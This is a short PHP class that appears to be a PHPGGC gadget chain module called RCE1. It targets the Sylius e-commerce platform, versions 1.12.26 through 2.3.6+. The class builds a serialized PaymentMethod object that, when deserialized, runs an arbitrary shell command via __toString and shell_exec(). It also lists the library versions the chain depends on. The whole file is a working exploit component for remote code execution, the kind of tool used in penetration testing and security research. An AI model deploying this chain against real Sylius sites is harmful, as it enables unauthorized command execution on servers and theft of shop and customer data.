<?php

namespace GadgetChain\Sylius;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.12.26 <= 2.3.6+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Uses gedmo/doctrine-extensions, installed by Sylius, and symfony/console >= 6.4.27, >= 7.3.5 or >= 8.0.0.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Sylius\Component\Payment\Model\PaymentMethod($parameters['command']);
    }
}
